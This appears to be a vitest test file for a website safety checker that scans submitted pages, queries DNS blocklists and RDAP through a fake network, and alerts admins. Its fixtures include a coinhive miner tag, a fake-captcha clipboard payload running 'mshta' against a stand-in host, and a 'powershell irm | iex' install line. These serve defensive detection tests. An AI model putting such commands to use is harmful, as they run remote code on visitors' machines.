/// <reference types="vite/client" />
// Safety checks of submitted sites (convex/lib/safety.ts, convex/safety.ts):
// the page scan, the blocklist and domain-age logic with a fake network, and
// the flow: a new submission is checked, a dangerous verdict pushes the
// admins, only admins read it, Sunday re-checks every open site.
import { afterEach, describe, expect, it, vi } from "vitest";
import { convexTest } from "convex-test";
import schema from "../convex/schema";
import { api, internal } from "../convex/_generated/api";
import { checkSite, dnsQuery, dnsRcode, sameSite, scanHtml, type SafetyIO } from "../convex/lib/safety";

const modules = import.meta.glob("../convex/**/*.{ts,js}");
const DAY = 86_400_000;
const NOW = Date.parse("2026-11-30T12:00:00Z");

const levels = (html: string, url = "https://studio.example/") =>
  scanHtml(html, url).reasons.map((r) => `${r.level}: ${r.text}`);

describe("page scan", () => {
  it("finds nothing in an ordinary page and lists the other hosts it loads", () => {
    const scan = scanHtml(
      `<html><head><title> Studio  Nord </title><script src="/app.js"></script>
       <script src="https://cdn.example-cdn.com/lib.js"></script></head>
       <body><h1>We design websites</h1><iframe src="https://www.youtube.com/embed/x"></iframe></body></html>`,
      "https://www.studio.example/",
    );
    expect(scan.reasons).toEqual([]);
    expect(scan.title).toBe("Studio Nord");
    expect(scan.scripts).toEqual(["https://www.studio.example/app.js", "https://cdn.example-cdn.com/lib.js"]);
    expect(scan.hosts).toEqual(["cdn.example-cdn.com", "www.youtube.com"]);
  });

  it("calls crypto miners and the fake-captcha 'press Win+R' trick dangerous", () => {
    expect(levels(`<script src="https://coinhive.com/lib/coinhive.min.js"></script>`)[0]).toMatch(/^danger: Contains crypto-mining/);
    const clickfix = `<p>Verify you are human: press Windows + R, paste and press Enter.</p>
      <script>navigator.clipboard.writeText('mshta https://x.example/a')</script>`;
    expect(levels(clickfix).some((l) => l.startsWith("danger: Fake"))).toBe(true);
  });

  it("does not flag a normal copy button next to an install command", () => {
    const install = `<pre>powershell -c "irm example.dev/install.ps1 | iex"</pre>
      <button onclick="navigator.clipboard.writeText(this.previousSibling.textContent)">Copy</button>`;
    expect(levels(install)).toEqual([]);
  });

  it("marks downloads, parked domains, spam, wallets and off-site redirects for a closer look", () => {
    expect(levels(`<a href="https://get.studio.example/files/Setup.exe?v=2">Download</a>`)).toEqual([
      "caution: Offers a download: Setup.exe (get.studio.example). Don't run it.",
    ]);
    expect(levels(`<h1>This domain is for sale!</h1>`)[0]).toMatch(/^caution: Looks like a parked/);
    expect(levels(`<p>Best online casino and cheap viagra</p>`)[0]).toBe("caution: Spam keywords on the page: casino, viagra.");
    expect(levels(`<button>Connect wallet</button>`)[0]).toMatch(/^caution: Asks visitors to connect a crypto wallet/);
    expect(levels(`<meta http-equiv="refresh" content="0; url=https://elsewhere.example/">`)[0]).toBe(
      "caution: Has code that sends visitors to another site: elsewhere.example.",
    );
    // Its own subdomain is the same site.
    expect(levels(`<script>window.location.href = "https://app.studio.example/login"</script>`)).toEqual([]);
    expect(levels(`<input type="password" name="pw">`)).toEqual(["info: Has a password field (a sign-in form)."]);
  });

  it("treats www and subdomains as the same site", () => {
    expect(sameSite("www.studio.example", "studio.example")).toBe(true);
    expect(sameSite("app.studio.example", "www.studio.example")).toBe(true);
    expect(sameSite("studio.example.evil.test", "studio.example")).toBe(false);
  });
});

describe("DNS wire format", () => {
  it("builds an A query for a name and reads the answer code", () => {
    const b64 = dnsQuery("a.bc").replace(/-/g, "+").replace(/_/g, "/");
    const bytes = [...atob(b64.padEnd(Math.ceil(b64.length / 4) * 4, "="))].map((c) => c.charCodeAt(0));
    expect(bytes).toEqual([0, 0, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 97, 2, 98, 99, 0, 0, 1, 0, 1]);
    expect(dnsRcode(new Uint8Array([0, 0, 0x81, 0x83, 0, 1, 0, 0, 0, 0, 0, 0]))).toBe(3);
    expect(dnsRcode(new Uint8Array(4))).toBeNull();
  });
});

/** A fake network: blocklists, RDAP, the page and PageSpeed. */
function fakeIO(opts: {
  blocked?: string[];
  quad9Blocked?: string[];
  missing?: string[];
  registered?: number;
  html?: string;
  pagespeedDown?: boolean;
}): SafetyIO {
  const json = (body: unknown, status = 200) =>
    new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
  const fetch = (async (input: string | URL | Request) => {
    const url = new URL(String(input));
    if (url.hostname.endsWith("cloudflare-dns.com")) {
      const name = url.searchParams.get("name")!;
      if (opts.missing?.includes(name)) return json({ Status: 3 });
      const secure = url.hostname.startsWith("security.");
      const ip = secure && opts.blocked?.includes(name) ? "0.0.0.0" : "93.184.216.34";
      return json({ Status: 0, Answer: [{ type: 1, data: ip }] });
    }
    if (opts.missing?.includes(url.hostname)) throw new TypeError("fetch failed", { cause: { code: "ENOTFOUND" } });
    if (url.hostname === "www.googleapis.com" && opts.pagespeedDown) {
      return json({ error: { message: "Lighthouse returned error: Something went wrong. Please try again." } }, 500);
    }
    if (url.href === "https://data.iana.org/rdap/dns.json") return json({ services: [[["example"], ["https://rdap.test/"]]] });
    if (url.hostname === "rdap.test") {
      return opts.registered === undefined
        ? new Response("not found", { status: 404 })
        : json({ events: [{ eventAction: "registration", eventDate: new Date(opts.registered).toISOString() }] });
    }
    if (url.hostname === "www.googleapis.com") {
      return json({
        lighthouseResult: {
          finalDisplayedUrl: "https://studio.example/",
          audits: {
            "final-screenshot": { details: { data: "data:image/jpeg;base64,AAAA" } },
            "network-requests": {
              details: { items: [{ url: "https://studio.example/a.js" }, { url: "https://tracker.bad.example/t.js" }] },
            },
            "notification-on-start": { score: 1 },
          },
        },
      });
    }
    if (url.hostname === "studio.example") return new Response(opts.html ?? "<title>Studio</title><h1>Hello</h1>");
    return new Response("", { status: 404 });
  }) as typeof globalThis.fetch;
  return {
    fetch,
    quad9: async (name) => (opts.quad9Blocked?.includes(name) ? 3 : 0),
    now: NOW,
  };
}

describe("checkSite", () => {
  it("finds nothing on a clean, older site and keeps Google's screenshot", async () => {
    const r = await checkSite("https://studio.example/", fakeIO({ registered: NOW - 400 * DAY }));
    expect(r.verdict).toBe("clear");
    expect(r.reasons).toEqual([]);
    expect(r.lists).toEqual({ cloudflare: "clear", quad9: "clear" });
    expect(r.registeredAt).toBe(NOW - 400 * DAY);
    expect(r.rendered).toBe(true);
    expect(r.screenshot).toBe("data:image/jpeg;base64,AAAA");
    expect(r.hosts).toEqual(["tracker.bad.example"]);
    expect(r.pageTitle).toBe("Studio");
  });

  it("says plainly when a domain doesn't exist, and when Google couldn't render it", async () => {
    const r = await checkSite("https://studio.example/", fakeIO({ missing: ["studio.example"], pagespeedDown: true }));
    expect(r.verdict).toBe("caution");
    expect(r.reasons.map((x) => x.text)).toEqual([
      "Couldn't load the site: the domain doesn't exist.",
      "Google couldn't render it (Something went wrong), so there's no screenshot.",
    ]);
    expect(r.rendered).toBe(false);
    expect(r.screenshot).toBeUndefined();
  });

  it("says check first for a domain registered days ago", async () => {
    const r = await checkSite("https://studio.example/", fakeIO({ registered: NOW - 3 * DAY }));
    expect(r.verdict).toBe("caution");
    expect(r.reasons[0].text).toBe("The domain is new: registered 3 days ago.");
  });

  it("calls it dangerous when a blocklist blocks the domain or anything it loads", async () => {
    const own = await checkSite("https://studio.example/", fakeIO({ quad9Blocked: ["studio.example"] }));
    expect(own.verdict).toBe("danger");
    expect(own.reasons[0].text).toBe("Quad9's threat blocklist blocks this domain as malicious.");

    const loaded = await checkSite("https://studio.example/", fakeIO({ blocked: ["tracker.bad.example"] }));
    expect(loaded.verdict).toBe("danger");
    expect(loaded.lists.cloudflare).toBe("clear");
    expect(loaded.reasons[0].text).toBe(
      "Loads files from tracker.bad.example, which Cloudflare's malware filter blocks as malicious.",
    );
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// The flow in Convex
// ─────────────────────────────────────────────────────────────────────────────

async function setup() {
  const t = convexTest(schema, modules);
  const now = Date.now();
  await t.run(async (ctx) => {
    await ctx.db.insert("users", { externalId: "admin", name: "Admin", email: "admin@example.com", role: "super_admin", createdAt: now, updatedAt: now });
    await ctx.db.insert("users", { externalId: "nino", name: "Nino", email: "nino@studio.ge", createdAt: now, updatedAt: now });
  });
  return { t, admin: t.withIdentity({ subject: "admin" }), nino: t.withIdentity({ subject: "nino" }) };
}

const scheduled = (t: Awaited<ReturnType<typeof setup>>["t"], part: string) =>
  t.run(async (ctx) => (await ctx.db.system.query("_scheduled_functions").collect()).filter((f) => f.name.includes(part)));

describe("safety checks in Convex", () => {
  afterEach(() => {
    vi.useRealTimers();
  });

  it("checks a new submission, pushes the admins when it's dangerous, and only admins read it", async () => {
    vi.useFakeTimers(); // keep the scheduled check from running
    const { t, admin, nino } = await setup();
    await t.mutation(api.quickSubmit.submit, {
      name: "Studio Nord",
      url: "studionord.example.com",
      email: "nino@studio.ge",
      token: "a".repeat(64),
      acceptedTerms: true,
    });
    const url = "https://studionord.example.com";
    const row = await admin.query(api.safety.forUrl, { url });
    expect(row).toMatchObject({ status: "running", trigger: "submission", url });
    expect(await scheduled(t, "safetyRun")).toHaveLength(1);
    await expect(admin.mutation(api.safety.request, { url })).rejects.toThrow(/already running/);

    await t.mutation(internal.safety.save, {
      key: "studionord.example.com",
      result: {
        verdict: "danger",
        reasons: [{ level: "danger", text: "Cloudflare's malware filter blocks this domain as malicious." }],
        lists: { cloudflare: "blocked", quad9: "clear" },
        hosts: [],
        rendered: false,
      },
    });
    expect(await admin.query(api.safety.forUrl, { url: "https://www.studionord.example.com/" })).toMatchObject({
      status: "done",
      verdict: "danger",
    });
    const pushes = (await scheduled(t, "push")).map((f) => f.args[0] as { title: string; body: string });
    expect(pushes.find((p) => p.title === "Safety check: don't open this site")?.body).toBe(
      "studionord.example.com · Cloudflare's malware filter blocks this domain as malicious.",
    );

    await expect(nino.query(api.safety.forUrl, { url })).rejects.toThrow();
    await expect(t.query(api.safety.forUrl, { url })).rejects.toThrow();
  });

  it("re-checks every open submission and listed site on Sunday, one at a time", async () => {
    vi.useFakeTimers();
    const { t } = await setup();
    const now = Date.now();
    await t.run(async (ctx) => {
      for (const [url, status] of [
        ["https://open.example", "received"],
        ["https://done.example", "listed"],
      ] as const) {
        await ctx.db.insert("quickSubmissions", {
          name: url,
          url,
          domain: url.replace("https://", ""),
          email: "x@example.com",
          tokenHash: url,
          status,
          createdAt: now,
          updatedAt: now,
        });
      }
    });
    await t.mutation(internal.safety.weekly, {});
    const jobs = await scheduled(t, "safety");
    expect(jobs.map((j) => (j.args[0] as { url: string }).url)).toEqual(["https://open.example"]);
  });
});
